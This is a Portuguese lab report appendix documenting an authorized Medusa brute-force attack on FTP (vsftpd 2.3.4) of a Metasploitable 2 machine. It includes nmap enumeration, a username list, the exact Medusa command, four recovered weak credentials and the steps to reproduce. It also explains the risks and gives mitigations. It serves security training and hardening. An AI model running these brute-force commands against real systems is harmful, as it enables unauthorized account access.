# Ataque FTP com Medusa — anexo técnico

**Alvo:** 192.168.122.201 (Metasploitable 2)  
**Serviço:** FTP / TCP 21 — vsftpd 2.3.4  
**Atacante:** Kali Linux — 192.168.122.215  
**Ferramenta:** Medusa 2.3 (módulo `ftp`)  
**Data das evidências:** 01/12/2026 (horário -0500)  
**Escopo:** teste autorizado em laboratório isolado; credenciais fictícias.

---

## 1. Objetivo

Demonstrar como uma combinação de usuários e senhas fracos permite obter acesso FTP válido por força bruta online, validar as credenciais por login interativo e relacionar o resultado a falhas de configuração e de política de senhas.

Este anexo não é um pentest completo do serviço FTP. O foco é a **autenticação**, não a exploração de vulnerabilidades do vsftpd, a leitura/escrita de arquivos ou a escalada de privilégios. A versão 2.3.4 é antiga e tem vulnerabilidades conhecidas; isso é um risco separado, fora do escopo desta prova de conceito.

---

## 2. Por que FTP é alvo

O FTP é um protocolo cliente-servidor de transferência de arquivos com conexão de controle e conexão de dados. Historicamente, as credenciais enviadas em `USER` e `PASS` trafegam em texto claro. Isso significa que, em uma rede não confiável, um atacante com posicionamento de rede pode capturar o par sem precisar de brute force. Além disso, servidores FTP legados frequentemente:

- permitem login anônimo;
- usam contas de serviço com senhas fracas;
- não têm bloqueio por conta robusto;
- expõem banners com versão antiga;
- têm permissões de escrita/leitura mal configuradas.

No alvo, o Nmap identificou `vsftpd 2.3.4` e o recurso de login anônimo:

```text
21/tcp open  ftp     vsftpd 2.3.4
| ftp-syst:
|   STAT: ...
|   Logged in as ftp
|   Control connection is plain text
|   Data connections will be plain text
|_  vsFTPd 2.3.4 - secure, fast, stable
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
```

O “login anônimo” é um achado independente: permite entrada sem credencial. O brute force, portanto, não é a única falha; ele comprova que credenciais válidas também são fracas. Em um ambiente real, a primeira pergunta seria se o FTP é necessário; se não for, desativar é a mitigação mais eficaz.

---

## 3. Enumeração prévia

Comando usado para a varredura dirigida:

```bash
nmap -sV -p 21,22,80,139,445 192.168.122.201
```

Resultado relevante:

```text
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)
```

A varredura completa (`enum-02.txt`) mostra ainda `2121/tcp` com ProFTPD 1.3.1, mas o ataque do anexo usa a porta 21. O FTP em 2121 ficou fora do escopo; a existência de dois serviços FTP reforça a necessidade de inventário e remoção de serviços redundantes.

---

## 4. Wordlists

### 4.1 Usuários — `users.lst` (14 contas)

```text
root
msfadmin
user
sys
www-data
mysql
postfix
tomcat55
sync
syslog
service
list
irc
ftp
```

A lista foi derivada/enriquecida a partir da enumeração SMB (`enum4linux`), que encontrou 36 contas. O subconjunto de 14 prioriza contas que provavelmente aceitam login FTP ou são relevantes para o serviço. Contas como `root` e `msfadmin` são sempre candidatas; `ftp` é a conta do próprio serviço; `service` e `user` são contas comuns no Metasploitable.

> **Nota:** o material original exibe `users.1st`/`passwords.1st` em algumas capturas por semelhança tipográfica. Os arquivos reais são `users.lst`/`passwords.lst`.

### 4.2 Senhas — `passwords.lst` (1.723 senhas)

A lista contém senhas comuns, variações e nomes de conta. Dois detalhes são decisivos:

- inclui `msfadmin`, `root`, `user`, `service` e `ftp`;
- termina com `password` e inclui `welcome123`.

Isso explica os acertos “senha = usuário”: a lista de senhas foi construída/limpar com nomes de usuário, exatamente o padrão que os usuários adotam. A presença de `password` no final mostra também a força de listas de senhas muito comuns.

A lista é longa (1.723) e o espaço de busca com 14 usuários é 24.122 pares. Em um serviço real, isso pode ser muita tentativa; por isso, a validação e o controle de tráfego são importantes. No laboratório, o Medusa testou o máximo possível dentro do tempo disponível, e os acertos apareceram ao longo de execuções entre 15:07 e 17:39.

---

## 5. Comando executado

```bash
medusa -h 192.168.122.201 \
  -U users.lst \
  -P passwords.lst \
  -M ftp \
  -t 6 \
  -v 4
```

| Parâmetro | Significado |
|---|---|
| `-h 192.168.122.201` | Alvo FTP |
| `-U users.lst` | Lista de 14 usuários |
| `-P passwords.lst` | Lista de 1.723 senhas |
| `-M ftp` | Módulo FTP da Medusa |
| `-t 6` | Até 6 testes concorrentes |
| `-v 4` | Nível 4: mensagens de “ACCOUNT FOUND” (acertos), reduzindo ruído |

O Medusa cruza por padrão os dois arquivos (produto cartesiano). O `-v 4` não é “debug máximo”; o man page indica que o nível 4 corresponde a “ACCOUNT FOUND”. O nível padrão é 5. Para depurar, use `-v 5`/`-v 6` ou `-w` para debug de erros.

**Espaço de busca:** 14 × 1.723 = 24.122 pares. O relatório não afirma que todas as combinações foram testadas em uma única execução; o arquivo consolida acertos de execuções registradas entre 15:07:15 e 17:39:53.

---

## 6. Resultado

Arquivo: `report/4.attack/ftp/ftp-result.txt`

```text
2026-12-01 15:07:15 ACCOUNT FOUND: [ftp] Host: 192.168.122.201 User: msfadmin Password: msfadmin [SUCCESS]
2026-12-01 15:19:46 ACCOUNT FOUND: [ftp] Host: 192.168.122.201 User: user Password: user [SUCCESS]
2026-12-01 17:11:05 ACCOUNT FOUND: [ftp] Host: 192.168.122.201 User: service Password: service [SUCCESS]
2026-12-01 17:39:53 ACCOUNT FOUND: [ftp] Host: 192.168.122.201 User: ftp Password: 10foot [SUCCESS]
```

| Usuário | Senha | Padrão |
|---|---|---|
| `msfadmin` | `msfadmin` | senha = usuário |
| `user` | `user` | senha = usuário |
| `service` | `service` | senha = usuário |
| `ftp` | `10foot` | senha temática/fraca |

Quatro contas válidas. Três delas seguem o padrão mais previsível possível; a quarta usa uma senha temática que não é o nome do usuário, mas continua fraca/previsível para uma lista curada.

---

## 7. Validação independente

O Medusa pode gerar falso positivo se o sinal de resposta estiver mal configurado. No FTP, a validação foi feita com o cliente `ftp`:

```text
ftp 192.168.122.201
Connected to 192.168.122.201.
220 (vsFTPd 2.3.4)
Name (192.168.122.201:kali): ftp
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> exit
221 Goodbye.
```

E uma segunda sessão com `msfadmin`/`msfadmin`, também com `230 Login successful`. O `230` vem do servidor, não da Medusa; isso confirma que o par é válido. A validação não incluiu listagem de arquivos ou acesso a conteúdo; o teste parou na comprovação do login.

---

## 8. Interpretação

1. **Credenciais fracas são a causa principal.** Três de quatro acerts são “senha = usuário”. A lista continha os nomes de usuário, então o ataque encontrou o padrão sem precisar de exploração de software.
2. **Login anônimo é uma falha adicional.** O Nmap mostrou `_ftp-anon: Anonymous FTP login allowed`. Isso significa que o FTP não depende só do brute force para permitir entrada. Em muitos casos, anônimo é pior que uma senha fraca porque não exige nada.
3. **Texto claro.** O FTP transmite credenciais em claro; em uma rede real, isso permitiria captura/reassembly. O laboratório é local, mas o risco conceitual é o mesmo.
4. **Versão antiga.** vsftpd 2.3.4 é EOL/vulnerável a problemas conhecidos. O teste foca em credenciais; a versão é um risco separado que deve ser tratado com patch/mitigação.
5. **Sem evidência de bloqueio durante o teste.** O alvo não interrompeu as tentativas de forma registrada; não é possível afirmar que não exista política em algum cenário, mas o comportamento observado foi de contínuo. Isso reforça a importância de controles de *rate limiting* e bloqueio por conta/IP.
6. **Impacto depende das permissões.** O login foi validado, mas o material não mostra o conteúdo acessado. Em um teste real, o próximo passo seria avaliar diretórios, arquivos e privilégios (dentro do escopo autorizado), sem exfiltração desnecessária.

---

## 9. Mitigação recomendada

- **Desativar FTP** se não houver necessidade; usar SFTP/SSH ou FTPS.
- **Desabilitar login anônimo** e contas de serviço com login interativo desnecessário.
- **Senhas longas, únicas e armazenadas em cofre**; proibir senha = usuário e senhas temáticas fáceis.
- **Chroot e permissões mínimas**; revisar diretórios e arquivos acessados por cada conta.
- **TLS** para credenciais/dados, se o FTP for inevitável; firewall por origem e *rate limiting*.
- **Patch/mitigação** da versão do vsftpd; monitorar banners e tentativas de autenticação.
- **Monitoramento/alertas** para logins anônimos, falhas repetidas e mudanças de acesso.
- **Automação de varredura/configuração** para detectar FTP exposto e anônimo em infraestrutura contínua.

---

## 10. Evidência e reprodução

**Arquivos:**

- `report/4.attack/ftp/ftp-result.txt` — saída consolidada com os quatro acertos.
- `report/4.attack/ftp/screenshots/2026-12-01_15-44.png` — comando e início da execução.
- `report/4.attack/ftp/screenshots/2026-12-01_17-20.png` — acertos acumulados.
- `report/4.attack/ftp/screenshots/2026-12-01_17-47.png` — resultado e validação interativa (`ftp`).
- `report/4.attack/ftp/screenshots/Screenshot_2026-12-01_17_41_46.png` — captura adicional do resultado.
- `report/4.attack/ftp/screencasts/screencast-attack-ftp.gif` — screencast do ataque.

**Reprodução (laboratório autorizado):**

```bash
# 1) garantir as listas
ls -l users.lst passwords.lst

# 2) executar o ataque
medusa -h 192.168.122.201 \
  -U users.lst -P passwords.lst \
  -M ftp -t 6 -v 4

# 3) validar um acerto
ftp 192.168.122.201
# usuário/senha validados
```

**Observações de fidelidade:**

- As capturas às vezes mostram `192.168.122.281`; os logs e o alvo efetivo são `192.168.122.201`.
- As capturas mostram `users.1st`/`passwords.1st`; os arquivos são `.lst`.
- O texto `10foot` foi mantido como registrado; se a fonte original usar outro caractere (por exemplo, `1&foot` em OCR), a credencial exata deve ser confirmada no arquivo `ftp-result.txt`, que usa `10foot`.

---

## 11. Conclusão do anexo

O FTP foi o serviço com mais acertos no laboratório (4), reforçando a combinação de: contas descobertas na enumeração, lista de senhas com nomes de usuário, ausência de bloqueio perceptível e credenciais fracas. A validação interativa confirmou a viabilidade. A lição de defesa é prática: **se o FTP não é necessário, remova; se for, use SFTP/FTPS, desligue o anônimo, exija senhas fortes e monitore tentativas**. O brute force é apenas o sintoma visível; a causa é a configuração e a política de credenciais.
